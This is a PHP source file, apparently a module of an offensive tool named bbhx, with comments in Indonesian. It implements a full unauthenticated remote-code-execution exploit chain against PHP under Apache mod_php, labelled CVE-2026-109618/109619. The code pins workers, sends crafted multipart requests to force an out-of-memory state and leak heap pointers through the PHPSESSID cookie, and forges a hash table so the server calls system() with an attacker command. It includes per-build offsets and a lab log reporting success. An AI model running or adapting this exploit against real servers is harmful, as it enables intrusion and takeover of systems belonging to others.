<?php
/**
 * bbhx — mod-php2shell
 * CVE-2026-109618 / CVE-2026-109619 (php2shell) — unauth RCE PHP core (CISA KEV).
 *
 * Bug (PHP 5.4 .. 8.5.11; fixed 8.2.35 / 8.3.36 / 8.4.27 / 8.5.12):
 *   - session.upload_progress + multipart memicu session init sebelum RINIT selesai;
 *   - OOM (zend_bailout) sebelum modules_activated -> shutdown PHP lompati
 *     zend_deactivate_modules() -> session RSHUTDOWN gak jalan -> PS(id) / PS(http_session_vars)
 *     nyangkut (dangling) di heap worker yang sama;
 *   - request berikutnya di worker yang sama reclaim heap itu -> bocorin pointer lewat
 *     Set-Cookie PHPSESSID (OOB read) -> hitung libphp base (zval_ptr_dtor - offset) +
 *     ZendMM main chunk -> forge HashTable pDestructor = zif_system -> system(cmd).
 *
 * Chain yang diimplementasi (production mod_php, stock php.ini-production):
 *   A1  chunked multipart (Transfer-Encoding: chunked, tanpa Content-Length -> lolos post_max_size)
 *       + query string 5 param 8-char -> OOM di php_url_encode/session_reset_id (END cleanup, send_cookie=1)
 *   B1  chunked multipart 33MB: 14x G:511 + G:400 + G:511 (forge zend_string len 0xC8000 di page 0x137)
 *       + 900 field array bersarang -> OOB Set-Cookie -> zval_ptr_dtor (most common qword) &
 *       2MiB bucket main chunk (count ~87, delta libphp-main 0x1A00000..0x1F00000)
 *   A2  cheap-OOM: 880 nested empty-file depth 64 + 115 filler -> PS(http_session_vars) dangling
 *   B2  fake reference spray (384B, 500+495 field) + fake zend_array di main+0xF8398
 *       pDestructor = libphp+0x465370 (zif_system), arg1 "cmd" -> system(cmd) saat shutdown
 *
 * Profil = exact build (sha256 libphp, offset, geometri heap, konfigurasi). Profil terverifikasi
 * cuma untuk official image php:8.4.26-apache amd64 (trixie, php.ini-production, prefork 150).
 * Build lain (8.3.35/8.4.25/8.5.11 dll) pakai chain legacy 4claude (display_errors=On) atau FPM
 * (cleanup=Off) -> beda bentuk request, belum didukung bbhx; lihat p2s_catalog().
 *
 * Catatan lab 2026-12-31/2027-01-01 (Docker php:8.4.26-apache di WSL2):
 *   - A1 (HTTP 500 OOM) + B1 (200, Set-Cookie ter-decode 819208 B, 6646 pointer unik,
 *     zval_ptr_dtor 1095x, bucket 7495/1095/87/79) deterministik;
 *   - KESALAHAN AWAL: scanner pointer dibatasi 0x7f0000000000.. -> di kernel WSL2
 *     (mmap_rnd_bits=32) heap/libphp bisa jatuh di 0x72..-0x79.., jadi window yang
 *     valid dianggap "0 pointer". Setelah rentang dilebarkan ke 0x600000000000..
 *     (x86_64 kanonik user-space) chain penuh sukses: single-worker, prefork 150
 *     (pin 149), 8/8 container fresh, dan Windows PHP 8.2.12 CLI (bukti --fetch).
 *   - A2+B2 (fake reference + pDestructor=zif_system) layout ht dicocokkan byte-per-byte
 *     dengan pure/mk_ht.py + pure/fake_ref_b.py; kalau leak/delta/proof gak lolos modul
 *     retry penuh dan jujur gagal; TIDAK PERNAH ngaku sukses tanpa proof.
 */

if (!defined('P2S_BOUNDARY')) define('P2S_BOUNDARY', 'CCCCCCCCCC');

/** daftar profil terkalibrasi (exact build) */
function p2s_profiles() {
    static $p = null;
    if ($p !== null) return $p;
    $sid32 = str_repeat('a', 32);
    $a1 = [
        'query' => '?q0000000=v&q0000001=v&q0000002=v&q0000003=v&q0000004=v',
        'sid_hex' => '00',
        'parts' => 860, 'depth' => 64, 'key_pad' => 90,
        'mix1' => 103, 'mix2' => 231,
        'fillers128' => 14, 'big' => 78, 'big_len' => 8000,
        'burners' => 20, 'burner_len' => 4000, 'progress_len' => 4000,
    ];
    $b1_fill = [];
    for ($i = 0; $i < 14; $i++) $b1_fill[] = ['pages' => 511, 'page' => 311];
    $b1_fill[] = ['pages' => 400, 'page' => 311];
    $b1_fill[] = ['pages' => 511, 'page' => 311];
    $p = [
        'php-8.4.26-mod-php-trixie-amd64' => [
            'name' => 'php-8.4.26-mod-php-trixie-amd64',
            'php' => '8.4.26', 'sapi' => 'mod_php', 'distro' => 'trixie', 'arch' => 'amd64',
            'image' => 'php:8.4.26-apache', 'chain' => 'production_modphp', 'verified' => true,
            'libphp_sha256' => '51663cf883b1223436d4c99f31dd0225735ea5573665e4242621eee7f4ee679c',
            'workers' => 150, // MaxRequestWorkers prefork official; holder = workers - 1 = 149
            'req' => [
                'memory_limit' => '128M', 'display_errors' => 'Off', 'post_max_size' => '8M',
                'session.upload_progress.enabled' => 'On', 'apache_mpm' => 'prefork',
            ],
            'off' => ['zif' => 0x465370, 'dtor' => 0x65eb60, 'htdata' => 0xf8398],
            // x86_64 kanonik user-space: mmap ASLR base bisa turun jauh di bawah 0x7f..
            // (WSL2 kernel mmap_rnd_bits=32 -> pointer heap/libphp bisa di 0x6f.. atau 0x79..,
            //  bukan cuma 0x7f.. seperti kernel standar mmap_rnd_bits=28). Terima 0x60..0x7f..
            'ptr_min' => 0x600000000000, 'ptr_max' => 0x800000000000,
            'main_bucket_count' => 87,
            'delta_min' => 0x1a00000, 'delta_max' => 0x1f00000,
            'fake_array_offset' => 0xf8398,
            'a1' => $a1,
            'b1' => [
                'sid' => 'a', 'progress' => 'k0', 'name_len' => 120,
                'fake_len' => 0xC8000, 'fill' => $b1_fill, 'nested' => 900,
            ],
            'a2' => ['sid' => $sid32, 'progress' => 'k0', 'fillers' => 115, 'parts' => 880, 'depth' => 64],
            'b2' => [
                'vl' => 384, 'before' => 500, 'after' => 495, 'name_len' => 10,
                'rc' => 1, 'val_type' => 0x107, 'sid' => $sid32, 'progress' => 'k0',
            ],
        ],
    ];
    return $p;
}

function p2s_profile_names() { return array_keys(p2s_profiles()); }

/**
 * katalog build yang sudah dikalibrasi publik (godylockz php2shell) + status dukungan di bbhx.
 * support: 'production' = chain di modul ini; 'legacy' = chain 4claude (display_errors=On) belum di-port;
 *          'fpm' = butuh session.upload_progress.cleanup=Off, belum didukung.
 */
function p2s_catalog() {
    return [
        'php-8.4.26-mod-php-trixie-amd64' => [
            'php' => '8.4.26', 'sapi' => 'mod_php', 'arch' => 'amd64', 'image' => 'php:8.4.26-apache',
            'support' => 'production', 'rce_verified_upstream' => true,
            'off' => ['zif' => 0x465370, 'dtor' => 0x65eb60, 'htdata' => 0xf8398],
            'note' => 'stock image, php.ini-production, prefork 150; profil yang dipakai modul ini',
        ],
        'php-8.3.35-bookworm-amd64' => [
            'php' => '8.3.35', 'sapi' => 'mod_php', 'arch' => 'amd64', 'image' => 'php:8.3.35-apache',
            'support' => 'legacy', 'rce_verified_upstream' => true,
            'off' => ['zif' => 0x3ac080, 'dtor' => 0x49ec50, 'htdata' => 0x6a0d8],
            'note' => 'legacy 4claude (display_errors=On, OOM 12M) — request shape beda, belum di-port',
        ],
        'php-8.4.25-bookworm-amd64' => [
            'php' => '8.4.25', 'sapi' => 'mod_php', 'arch' => 'amd64', 'image' => 'php:8.4.25-apache',
            'support' => 'legacy', 'rce_verified_upstream' => true,
            'off' => ['zif' => 0x464c70, 'dtor' => 0x65dc60, 'htdata' => 0x690d8],
            'note' => 'legacy 4claude (display_errors=On, OOM 12M) — belum di-port',
        ],
        'php-8.4.26-bookworm-amd64' => [
            'php' => '8.4.26', 'sapi' => 'mod_php', 'arch' => 'amd64', 'image' => 'php:8.4.26-apache',
            'support' => 'legacy', 'rce_verified_upstream' => true,
            'off' => ['zif' => 0x465370, 'dtor' => 0x65eb60, 'htdata' => 0x690d8],
            'note' => 'legacy 4claude (display_errors=On) — kalau target ternyata bookworm + display_errors=On pakai ini (belum di-port)',
        ],
        'php-8.5.11-bookworm-amd64' => [
            'php' => '8.5.11', 'sapi' => 'mod_php', 'arch' => 'amd64', 'image' => 'php:8.5.11-apache',
            'support' => 'legacy', 'rce_verified_upstream' => true,
            'off' => ['zif' => 0x5996e0, 'dtor' => 0x7b47a0, 'htdata' => 0x690d8],
            'note' => 'legacy 4claude; catatan upstream: proof production OOM belum ada — belum di-port',
        ],
        'php-8.3.33-bookworm-amd64' => [
            'php' => '8.3.33', 'sapi' => 'mod_php', 'arch' => 'amd64', 'image' => 'php:8.3.33-apache',
            'support' => 'none', 'rce_verified_upstream' => false,
            'off' => ['zif' => 0x3abf80, 'dtor' => 0x49e650, 'htdata' => 0x690d8],
            'note' => 'upstream cuma leak (stage 3 belum), belum ada RCE',
        ],
        'php-7.4.33-fpm-bullseye-amd64' => [
            'php' => '7.4.33', 'sapi' => 'fpm', 'arch' => 'amd64', 'image' => 'php:7.4-fpm',
            'support' => 'fpm', 'rce_verified_upstream' => true, 'off' => ['zif' => 0x427720, 'dtor' => 0x509c30, 'htdata' => 0],
            'note' => 'FPM, wajib session.upload_progress.cleanup=Off; belum didukung bbhx',
        ],
        'php-8.4.26-fpm-trixie-amd64' => [
            'php' => '8.4.26', 'sapi' => 'fpm', 'arch' => 'amd64', 'image' => 'php:8.4.26-fpm',
            'support' => 'fpm', 'rce_verified_upstream' => true, 'off' => ['zif' => 0x50a0f0, 'dtor' => 0x7038e0, 'htdata' => 0],
            'note' => 'FPM, wajib cleanup=Off (cleanup=On crash); belum didukung bbhx',
        ],
        'php-lab' => [
            'php' => null, 'sapi' => 'mod_php', 'arch' => 'amd64', 'image' => 'custom',
            'support' => 'legacy', 'rce_verified_upstream' => true, 'off' => ['zif' => 0x43a870, 'dtor' => 0x613c50, 'htdata' => 0x6e0d8],
            'note' => 'lab custom (Apache 2.4.68 + PHP minimal) — belum di-port',
        ],
    ];
}

/** cari entri katalog untuk versi PHP tertentu -> list [name, entry] (support production/legacy/fpm) */
function p2s_catalog_for_version($pv) {
    $out = [];
    $pv = stack_norm_ver($pv);
    if ($pv === null) return $out;
    foreach (p2s_catalog() as $name => $e) {
        if (!empty($e['php']) && version_compare($pv, $e['php'], '==')) $out[] = [$name, $e];
    }
    return $out;
}

/** gate versi PHP pakai DB stack (CVE-2026-109618): ['state' => vuln|safe|unknown, 'version', 'entry'] */
function p2s_gate(array $fp) {
    $entry = null;
    foreach ((vuln_db()['stack']['php'] ?? []) as $e) {
        if (($e['id'] ?? '') === 'CVE-2026-109618') { $entry = $e; break; }
    }
    $pv = $fp['php_version'] ?? null;
    if ($entry === null) return ['state' => 'unknown', 'version' => $pv, 'entry' => null];
    if ($pv === null || $pv === '') return ['state' => 'unknown', 'version' => null, 'entry' => $entry];
    $r = stack_ver_vuln($pv, $entry);
    return ['state' => $r === true ? 'vuln' : ($r === false ? 'safe' : 'unknown'), 'version' => $pv, 'entry' => $entry];
}

/** pilih profil: explicit --profile atau auto (PHP versi sama + Apache) -> [profile|null, alasan] */
function p2s_pick_profile(array $fp, $name = null) {
    $all = p2s_profiles();
    if ($name !== null && $name !== '') {
        if (!isset($all[$name])) {
            return [null, 'profile tidak dikenal: ' . $name . ' (tersedia: ' . implode(', ', p2s_profile_names()) . ')'];
        }
        $p = $all[$name];
        if (($p['chain'] ?? '') !== 'production_modphp') {
            return [null, 'profile ' . $name . ' pakai chain ' . $p['chain'] . ' yang belum didukung bbhx'];
        }
        return [$p, 'explicit --profile'];
    }
    $srv = $fp['server'] ?? [];
    $prod = $srv['product'] ?? null;
    if ($prod !== null && $prod !== 'apache') {
        return [null, 'web server ' . $prod . ' (bukan Apache mod_php prefork) — chain bbhx baru untuk Apache mod_php prefork'];
    }
    $pv = stack_norm_ver($fp['php_version'] ?? null);
    if ($pv === null) return [null, 'versi PHP tidak ketahuan — butuh --profile manual'];
    $matches = [];
    foreach ($all as $p) {
        if (($p['chain'] ?? '') !== 'production_modphp') continue;
        if (version_compare($pv, $p['php'], '==')) $matches[] = $p;
    }
    if (!$matches) {
        $cat = p2s_catalog_for_version($pv);
        if ($cat) {
            $parts = [];
            foreach ($cat as $ce) $parts[] = $ce[0] . ' (' . $ce[1]['support'] . ': ' . $ce[1]['note'] . ')';
            return [null, 'PHP ' . $pv . ' ada di katalog build yang dikalibrasi tapi belum didukung chain bbhx: ' . implode('; ', $parts)];
        }
        return [null, 'tidak ada profil terkalibrasi untuk PHP ' . $pv . ' + Apache (profil didukung: ' . implode(', ', p2s_profile_names()) . ')'];
    }
    return [$matches[0], 'auto (PHP ' . $pv . ' + Apache' . ($prod === null ? ', web server tidak terdeteksi -> asumsi Apache' : '') . ')'];
}

/** parse hex/dec string -> int */
function p2s_hex($v) {
    $v = trim((string) $v);
    if ($v === '') return null;
    if (stripos($v, '0x') === 0) $v = substr($v, 2);
    if (!preg_match('/^[0-9a-fA-F]+$/', $v)) return null;
    $n = 0;
    $len = strlen($v);
    for ($i = 0; $i < $len; $i++) {
        $d = hexdec($v[$i]);
        if ($n > (PHP_INT_MAX - $d) / 16) return null;
        $n = $n * 16 + $d;
    }
    return $n;
}

/** target mentah dari Http::$base: scheme/host/port/path (path direktori -> +index.php) */
function p2s_target(Http $h) {
    $p = parse_url($h->base);
    $scheme = strtolower($p['scheme'] ?? 'http');
    $host = $p['host'] ?? '';
    $port = (int) ($p['port'] ?? ($scheme === 'https' ? 443 : 80));
    $path = $p['path'] ?? '/';
    if ($path === '') $path = '/';
    $last = basename($path);
    if (strpos($last, '.') === false) $path = rtrim($path, '/') . '/index.php';
    return ['scheme' => $scheme, 'host' => $host, 'port' => $port, 'path' => $path, 'base' => $h->base];
}

function p2s_host_hdr(array $t) {
    return $t['host'] . ':' . $t['port'];
}

/** koneksi TCP/TLS mentah; return resource|false */
function p2s_connect(array $t, $timeout, &$err = null) {
    $remote = ($t['scheme'] === 'https' ? 'ssl://' : 'tcp://') . $t['host'] . ':' . $t['port'];
    $ctx = stream_context_create(['ssl' => [
        'verify_peer' => false, 'verify_peer_name' => false, 'allow_self_signed' => true,
        'SNI_enabled' => true, 'peer_name' => trim($t['host'], '[]'),
    ]]);
    $errno = 0; $errstr = '';
    $s = @stream_socket_client($remote, $errno, $errstr, $timeout, STREAM_CLIENT_CONNECT, $ctx);
    if (!$s) { $err = $errstr !== '' ? $errstr : ('errno ' . $errno); return false; }
    stream_set_timeout($s, (int) max(1, ceil($timeout)));
    return $s;
}

/** tulis semua byte ke socket */
function p2s_write_all($s, $data) {
    $len = strlen($data); $off = 0;
    while ($off < $len) {
        $piece = ($len - $off > 65536) ? substr($data, $off, 65536) : substr($data, $off);
        $n = @fwrite($s, $piece);
        if ($n === false || $n === 0) return false;
        $off += $n;
    }
    return true;
}

/** raw response reader (sampai EOF / cap / timeout) */
function p2s_read_response($s, $cap, $timeout) {
    $resp = '';
    $deadline = microtime(true) + $timeout;
    while (strlen($resp) < $cap && microtime(true) < $deadline) {
        $chunk = @fread($s, 65536);
        if ($chunk === false) break;
        if ($chunk === '') {
            $m = stream_get_meta_data($s);
            if (!empty($m['timed_out']) || !empty($m['eof']) || feof($s)) break;
            usleep(2000);
            continue;
        }
        $resp .= $chunk;
    }
    return $resp;
}

/** writer: buffer + flush berkala; chunked = bungkus tiap flush dgn ukuran hex */
function p2s_w_init(&$w, $sock, $chunked) { $w = ['s' => $sock, 'ch' => (bool) $chunked, 'buf' => '', 'err' => false]; }
function p2s_w_flush(&$w) {
    if ($w['err']) return false;
    if ($w['buf'] === '') return true;
    $out = $w['ch'] ? (dechex(strlen($w['buf'])) . "\r\n" . $w['buf'] . "\r\n") : $w['buf'];
    $w['buf'] = '';
    if (!p2s_write_all($w['s'], $out)) { $w['err'] = true; return false; }
    return true;
}
function p2s_w(&$w, $data) {
    if ($w['err']) return false;
    $w['buf'] .= $data;
    if (strlen($w['buf']) >= 65536) return p2s_w_flush($w);
    return true;
}
function p2s_w_rep(&$w, $ch, $n) {
    while ($n > 0) {
        $k = $n > 65536 ? 65536 : $n;
        if (!p2s_w($w, str_repeat($ch, $k))) return false;
        $n -= $k;
    }
    return true;
}
function p2s_w_end(&$w) {
    if (!p2s_w_flush($w)) return false;
    if ($w['ch'] && !p2s_write_all($w['s'], "0\r\n\r\n")) { $w['err'] = true; return false; }
    return true;
}

function p2s_status_line($raw) {
    $raw = (string) $raw;
    if ($raw === '') return '';
    $p = strpos($raw, "\r\n");
    $line = $p === false ? $raw : substr($raw, 0, $p);
    return trim($line);
}
function p2s_status_code($raw) {
    $line = p2s_status_line($raw);
    if (preg_match('#^HTTP/\S+\s+(\d{3})#', $line, $m)) return (int) $m[1];
    return 0;
}

/** header request + body writer untuk satu request; return [sock, writer] */
function p2s_open_req(array $t, $method, $path, array $headers, $timeout, &$w, $chunked) {
    $s = p2s_connect($t, 10, $err);
    if (!$s) return null;
    $hdr = $method . ' ' . $path . " HTTP/1.1\r\nHost: " . p2s_host_hdr($t) . "\r\n";
    foreach ($headers as $k => $v) $hdr .= $k . ': ' . $v . "\r\n";
    $hdr .= "Connection: close\r\n\r\n";
    if (!p2s_write_all($s, $hdr)) { fclose($s); return null; }
    p2s_w_init($w, $s, $chunked);
    return $s;
}

/** satu field multipart (dengan penutup CRLF) */
function p2s_part(&$w, $name, $value, $filename = null, $ctype = null) {
    $h = '--' . P2S_BOUNDARY . "\r\nContent-Disposition: form-data; name=\"" . $name . '"';
    if ($filename !== null) $h .= '; filename="' . $filename . '"';
    $h .= "\r\n";
    if ($ctype !== null) $h .= 'Content-Type: ' . $ctype . "\r\n";
    $h .= "\r\n";
    if (!p2s_w($w, $h)) return false;
    if ($value !== '' && !p2s_w($w, $value)) return false;
    return p2s_w($w, "\r\n");
}

/** request multipart polos (Content-Length) dari body string -> raw response */
function p2s_post_plain(array $t, $path, $body, $timeout, $read_cap = 65536) {
    $s = p2s_connect($t, 10, $err);
    if (!$s) return ['raw' => '', 'error' => $err];
    $hdr = 'POST ' . $path . " HTTP/1.1\r\nHost: " . p2s_host_hdr($t) . "\r\n"
        . 'Content-Type: multipart/form-data; boundary=' . P2S_BOUNDARY . "\r\n"
        . 'Content-Length: ' . strlen($body) . "\r\nConnection: close\r\n\r\n";
    $okSend = p2s_write_all($s, $hdr . $body);
    if ($okSend) @stream_set_timeout($s, (int) max(1, ceil($timeout)));
    $raw = $okSend ? p2s_read_response($s, $read_cap, $timeout) : '';
    fclose($s);
    return ['raw' => $raw, 'error' => $okSend ? null : 'send gagal'];
}

/** GET polos HTTP/1.0 (warm worker) */
function p2s_warm(array $t) {
    $s = p2s_connect($t, 5, $err);
    if (!$s) return false;
    p2s_write_all($s, 'GET ' . $t['path'] . " HTTP/1.0\r\nHost: x\r\n\r\n");
    @fread($s, 1024);
    fclose($s);
    return true;
}

// ------------------------------------------------------------------ body builders

/** nama field nested: files[Rxxxxx + K*key_pad][a][a]... */
function p2s_nest_name($i, $depth, $key_pad = 0) {
    return 'files[R' . sprintf('%05d', $i) . str_repeat('K', $key_pad) . ']' . str_repeat('[a]', $depth - 2);
}

/** A1: END-cleanup send_cookie OOM (chunked, query string bikin slot mod_data/id pas) */
function p2s_send_a1(array $t, array $prof, $timeout, $read_cap = 65536) {
    $a = $prof['a1'];
    $w = null;
    $s = p2s_open_req($t, 'POST', $t['path'] . $a['query'], [
        'Content-Type' => 'multipart/form-data; boundary=' . P2S_BOUNDARY,
        'Transfer-Encoding' => 'chunked',
    ], $timeout, $w, true);
    if (!$s) return ['raw' => '', 'error' => 'connect gagal'];
    p2s_part($w, 'PHPSESSID', hex2bin($a['sid_hex']));
    for ($i = 0; $i < $a['parts']; $i++) {
        $h = '--' . P2S_BOUNDARY . "\r\nContent-Disposition: form-data; name=\"" . p2s_nest_name($i, $a['depth'], $a['key_pad']) . '"';
        if ($i === 0) $h .= '; filename="A"';
        elseif ($i === 1) $h .= '; filename="A"';
        else $h .= '; filename=""';
        $ct = $i === 0 ? str_repeat('C', $a['mix1']) : ($i === 1 ? str_repeat('C', $a['mix2']) : 'application/octet-stream');
        $h .= "\r\nContent-Type: " . $ct . "\r\n\r\n";
        if (!p2s_w($w, $h)) break;
    }
    for ($i = 0; $i < $a['fillers128']; $i++) {
        $name = substr(str_pad(sprintf('f%04d', $i), 103, 'x'), 0, 103);
        if (!p2s_part($w, $name, str_repeat('v', 8))) break;
    }
    for ($i = 0; $i < $a['big'] && !$w['err']; $i++) {
        if (!p2s_w($w, '--' . P2S_BOUNDARY . "\r\nContent-Disposition: form-data; name=\"b" . sprintf('%04d', $i) . "\"\r\n\r\n")) break;
        if (!p2s_w_rep($w, 'B', $a['big_len'])) break;
        if (!p2s_w($w, "\r\n")) break;
    }
    for ($i = 0; $i < $a['burners'] && !$w['err']; $i++) {
        if (!p2s_w($w, '--' . P2S_BOUNDARY . "\r\nContent-Disposition: form-data; name=\"u" . sprintf('%02d', $i) . "\"\r\n\r\n")) break;
        if (!p2s_w_rep($w, 'U', $a['burner_len'])) break;
        if (!p2s_w($w, "\r\n")) break;
    }
    if (!$w['err']) {
        p2s_w($w, '--' . P2S_BOUNDARY . "\r\nContent-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"\r\n\r\n");
        p2s_w_rep($w, 'k', $a['progress_len']);
        p2s_w($w, "\r\n");
    }
    if (!$w['err']) p2s_w($w, '--' . P2S_BOUNDARY . "--\r\n");
    p2s_w_end($w);
    @stream_set_timeout($s, (int) max(1, ceil($timeout)));
    $raw = p2s_read_response($s, $read_cap, $timeout);
    fclose($s);
    return ['raw' => $raw, 'error' => $w['err'] ? 'send error / koneksi putus' : null];
}

/** value G:<pages>:<page> — isi 'A' penuh + fake zend_string header (rc=0 type=0x16 len=fake) di page*0x1000 */
function p2s_forge_fill($pages, $page, $fake_len, $idx) {
    $L = $pages * 4096 - 25;
    $hdr = $page * 0x1000 - 0x1018;
    $tag = sprintf('/%02d', $idx % 100) . 'BBBBB';
    if ($hdr < 0 || $hdr + 0x20 > $L) return str_repeat('A', $L);
    $head = str_repeat('A', $hdr) . pack('VV', 0, 0x16) . pack('P', 0) . pack('P', $fake_len) . $tag;
    return $head . str_repeat('A', $L - strlen($head));
}

/** B1: stale-id OOB read via Set-Cookie (chunked, 33MB) */
function p2s_send_b1(array $t, array $prof, $timeout, $read_cap = 4194304) {
    $b = $prof['b1'];
    $w = null;
    $s = p2s_open_req($t, 'POST', $t['path'], [
        'Content-Type' => 'multipart/form-data; boundary=' . P2S_BOUNDARY,
        'Transfer-Encoding' => 'chunked',
    ], $timeout, $w, true);
    if (!$s) return ['raw' => '', 'error' => 'connect gagal'];
    p2s_part($w, 'PHPSESSID', $b['sid']);
    p2s_part($w, 'PHP_SESSION_UPLOAD_PROGRESS', $b['progress']);
    $idx = 0;
    foreach ($b['fill'] as $f) {
        $name = substr(str_pad(sprintf('f%04d', $idx), $b['name_len'], 'f'), 0, $b['name_len']);
        $val = p2s_forge_fill($f['pages'], $f['page'], $b['fake_len'], $idx);
        p2s_part($w, $name, $val);
        unset($val);
        $idx++;
        if ($w['err']) break;
    }
    for ($j = 0; $j < $b['nested'] && !$w['err']; $j++) {
        p2s_part($w, sprintf('x%05d', $idx) . str_repeat('[a]', 12), 'v');
        $idx++;
    }
    if (!$w['err']) p2s_w($w, '--' . P2S_BOUNDARY . "--\r\n");
    p2s_w_end($w);
    @stream_set_timeout($s, (int) max(1, ceil($timeout)));
    $raw = p2s_read_response($s, $read_cap, $timeout);
    fclose($s);
    return ['raw' => $raw, 'error' => $w['err'] ? 'send error / koneksi putus' : null];
}

/** body A2: cheap-OOM (880 nested empty-file + 115 filler) */
function p2s_a2_body(array $prof) {
    $a = $prof['a2'];
    $out = '';
    $out .= p2s_part_str('PHPSESSID', $a['sid']);
    $out .= p2s_part_str('PHP_SESSION_UPLOAD_PROGRESS', $a['progress']);
    for ($i = 0; $i < $a['fillers']; $i++) $out .= p2s_part_str(sprintf('%03d', $i), 'x');
    for ($i = 0; $i < $a['parts']; $i++) {
        $out .= '--' . P2S_BOUNDARY . "\r\nContent-Disposition: form-data; name=\"" . p2s_nest_name($i, $a['depth'], 0)
            . "\"; filename=\"\"\r\nContent-Type: application/octet-stream\r\n\r\n";
    }
    $out .= '--' . P2S_BOUNDARY . "--\r\n";
    return $out;
}
function p2s_part_str($name, $value) {
    return '--' . P2S_BOUNDARY . "\r\nContent-Disposition: form-data; name=\"" . $name . "\"\r\n\r\n" . $value . "\r\n";
}

/** fake zend_array + execute_data + zend_string (384B); pDestructor = zif_system */
function p2s_build_ht($S, $zif, $cmd) {
    $size = 384;
    $ht = str_repeat("\0", $size);
    $put = function (&$buf, $off, $bytes) { $buf = substr_replace($buf, $bytes, $off, strlen($bytes)); };
    $put($ht, 0x00, pack('VV', 1, 7));
    $put($ht, 0x08, pack('VV', 0x10, 0xFFFFFFF8));
    $put($ht, 0x10, pack('P', $S + 0x20));
    $put($ht, 0x18, pack('VV', 1, 1));
    $put($ht, 0x20, pack('VV', 8, 0));
    $put($ht, 0x28, pack('P', 0));
    $put($ht, 0x30, pack('P', $zif));
    $E = 0x20;
    $put($ht, $E + 0x00, pack('P', 0));
    $put($ht, $E + 0x08, pack('P', 0));
    $put($ht, $E + 0x10, pack('P', $zif));
    $put($ht, $E + 0x18, pack('P', 0));
    $put($ht, $E + 0x20, pack('P', 0));
    $put($ht, $E + 0x28, pack('V', 0));
    $put($ht, $E + 0x2C, pack('V', 1));      // num_args = 1
    $put($ht, $E + 0x30, pack('P', 0));
    $put($ht, $E + 0x38, pack('P', 0));
    $put($ht, $E + 0x40, pack('V', 0));
    $put($ht, $E + 0x50, pack('P', $S + 0x80)); // arg1 value -> fake zend_string
    $put($ht, $E + 0x58, pack('V', 6));      // arg1 IS_STRING
    $put($ht, 0x80, pack('VV', 1, 0x106));
    $put($ht, 0x88, pack('P', 0));
    $put($ht, 0x90, pack('P', strlen($cmd)));
    $put($ht, 0x98, $cmd . "\0");
    return $ht;
}

/** spray 32-byte fake zend_reference tiap 32 byte mulai offset 8 */
function p2s_spray($vl, $ptr, $rc, $val_type) {
    $v = str_repeat('S', $vl);
    $ref = pack('V', $rc) . "\x0A" . "\0\0\0" . pack('P', $ptr) . pack('V', $val_type) . str_repeat("\0", 12);
    for ($o = 8; $o + 32 <= $vl; $o += 32) $v = substr_replace($v, $ref, $o, 32);
    return $v;
}

/** body B2: reference consumer (spray sebelum/sesudah + field ht) */
function p2s_b2_body(array $prof, $S, $zif, $cmd) {
    $b = $prof['b2'];
    $spray = p2s_spray($b['vl'], $S, $b['rc'], $b['val_type']);
    $ht = p2s_build_ht($S, $zif, $cmd);
    $out = '';
    for ($i = 0; $i < $b['before']; $i++) $out .= p2s_part_str(substr('s' . sprintf('%09d', $i), 0, $b['name_len']), $spray);
    $out .= p2s_part_str('ht', $ht);
    $out .= p2s_part_str('PHPSESSID', $b['sid']);
    $out .= p2s_part_str('PHP_SESSION_UPLOAD_PROGRESS', $b['progress']);
    for ($i = 0; $i < $b['after']; $i++) $out .= p2s_part_str(substr('t' . sprintf('%09d', $i), 0, $b['name_len']), $spray);
    $out .= '--' . P2S_BOUNDARY . "--\r\n";
    return $out;
}

/** hold workers-1 koneksi (prefork Apache) supaya A1/B1/A2/B2 jatuh di child yang sama */
function p2s_pin_workers(array $t, $workers) {
    $holders = [];
    if ($workers <= 1) return $holders;
    $n = $workers - 1;
    for ($i = 0; $i < $n; $i++) {
        $s = p2s_connect($t, 5, $err);
        if (!$s) break;
        $req = 'POST ' . $t['path'] . " HTTP/1.1\r\nHost: " . p2s_host_hdr($t) . "\r\n"
            . "Content-Type: application/x-www-form-urlencoded\r\nContent-Length: 1048576\r\n\r\nx";
        if (!p2s_write_all($s, $req)) { fclose($s); break; }
        $holders[] = $s;
        usleep(10000);
    }
    usleep(800000);
    return $holders;
}

// ------------------------------------------------------------------ leak parser

function p2s_cookie_from_resp($resp) {
    $marker = 'Set-Cookie: PHPSESSID=';
    $i = strpos($resp, $marker);
    if ($i === false) {
        $i = stripos($resp, $marker);
        if ($i === false) return null;
        $marker = substr($resp, $i, strlen($marker));
    }
    $rest = substr($resp, $i + strlen($marker));
    $eol = strpos($rest, "\r\n");
    $val = $eol === false ? $rest : substr($rest, 0, $eol);
    return rawurldecode($val);
}

/** parse window leak: qword pointer user-space -> zval_ptr_dtor (modus) -> libphp; bucket 2MiB -> main chunk */
function p2s_parse_leak($resp, array $prof) {
    $dec = p2s_cookie_from_resp($resp);
    if ($dec === null) {
        return ['ok' => false, 'error' => 'tidak ada Set-Cookie PHPSESSID (resp ' . strlen((string) $resp) . ' B)', 'decoded' => 0];
    }
    $len = strlen($dec);
    if ($len < 64) {
        return ['ok' => false, 'error' => 'cookie PHPSESSID cuma ' . $len . ' B (bukan hasil OOB read)', 'decoded' => $len];
    }
    $pmin = $prof['ptr_min']; $pmax = $prof['ptr_max'];
    $counts = []; $buckets = [];
    for ($off = 0; $off + 8 <= $len; $off += 8) {
        $q = unpack('P', substr($dec, $off, 8));
        $q = $q[1];
        if ($q < $pmin || $q >= $pmax) continue;
        if (isset($counts[$q])) $counts[$q]++; else $counts[$q] = 1;
        $bk = $q & ~0x1FFFFF;
        if (isset($buckets[$bk])) $buckets[$bk]++; else $buckets[$bk] = 1;
    }
    if (!$counts) {
        return ['ok' => false, 'error' => 'tidak ada pointer heap di window leak (decoded ' . $len . ' B)', 'decoded' => $len];
    }
    arsort($counts, SORT_NUMERIC);
    reset($counts);
    $zdtor = key($counts);
    $dtorN = current($counts);
    $lib = $zdtor - $prof['off']['dtor'];
    arsort($buckets, SORT_NUMERIC);
    $id_bucket = null;
    foreach ($buckets as $bk => $c) { $id_bucket = $bk; break; }
    $lib_bucket = $zdtor & ~0x1FFFFF;
    $cands = [];
    foreach ($buckets as $bk => $c) {
        if ($bk === $lib_bucket || $bk === $id_bucket) continue;
        $cands[$bk] = $c;
    }
    $mbc = $prof['main_bucket_count'];
    uksort($cands, function ($a, $b) use ($cands, $mbc) {
        $da = abs($cands[$a] - $mbc); $db = abs($cands[$b] - $mbc);
        if ($da !== $db) return $da < $db ? -1 : 1;
        if ($cands[$a] !== $cands[$b]) return $cands[$a] > $cands[$b] ? -1 : 1;
